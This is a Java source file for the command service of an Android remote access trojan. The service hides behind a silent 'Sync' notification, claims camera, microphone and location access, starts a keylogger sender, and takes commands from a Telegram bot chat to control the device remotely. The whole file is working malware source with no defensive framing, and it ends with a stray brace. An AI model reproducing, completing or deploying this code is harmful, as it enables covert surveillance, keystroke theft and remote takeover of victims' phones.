package com.x.rat;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.concurrent.atomic.AtomicBoolean;

public class BotService extends Service {

    private final AtomicBoolean running = new AtomicBoolean(true);
    private long offset;
    private CommandHandler handler;

    @Override
    public void onCreate() {
        super.onCreate();
        offset = Prefs.getOffset(this);
        handler = new CommandHandler(this);
        startFg();
        
        // Start keylog auto-sender
        new Thread(new KeylogSender(this)).start();
    }

    private void startFg() {
        Notification n;
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm.getNotificationChannel("sys") == null) {
                NotificationChannel ch = new NotificationChannel("sys", "Sync", NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.enableVibration(false);
                nm.createNotificationChannel(ch);
            }
            n = new Notification.Builder(this, "sys")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("Sync")
                .setContentText("Syncing")
                .setOngoing(true)
                .build();
        } else {
            n = new Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setContentTitle("Sync")
                .setContentText("Syncing")
                .setOngoing(true)
                .build();
        }

        int type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
        if (Build.VERSION.SDK_INT >= 30) {
            try {
                type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                     | ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
            } catch (Throwable ignored) {}
        }

        try {
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(1, n, type);
            } else {
                startForeground(1, n);
            }
        } catch (Exception e) {
            startForeground(1, n);
        }
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        new Thread(this::pollLoop, "poll").start();
        return START_STICKY;
    }

    private void pollLoop() {
        while (running.get()) {
            try {
                String resp = Telegram.httpGet(Telegram.API + "/getUpdates?timeout=25&offset=" + offset);
                JSONObject j = new JSONObject(resp);
                if (!j.optBoolean("ok")) {
                    Thread.sleep(3000);
                    continue;
                }
                JSONArray arr = j.getJSONArray("result");
                for (int k = 0; k < arr.length(); k++) {
                    JSONObject upd = arr.getJSONObject(k);
                    offset = upd.getLong("update_id") + 1;
                    Prefs.setOffset(this, offset);
                    JSONObject msg = upd.optJSONObject("message");
                    if (msg == null) continue;
                    long chat = msg.getJSONObject("chat").getLong("id");
                    if (!String.valueOf(chat).equals(Telegram.CHAT)) continue;
                    String text = msg.optString("text", "");
                    if (text.isEmpty()) continue;
                    try {
                        handler.handle(chat, text, msg);
                    } catch (Exception e) {
                        Telegram.sendText(chat, "handler err: " + e.getMessage());
                    }
                }
            } catch (Exception e) {
                Log.e("BotService", "poll", e);
                try { Thread.sleep(3000); } catch (Exception ignored) {}
            }
        }
    }

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        running.set(false);
        super.onDestroy();
    }
                    }
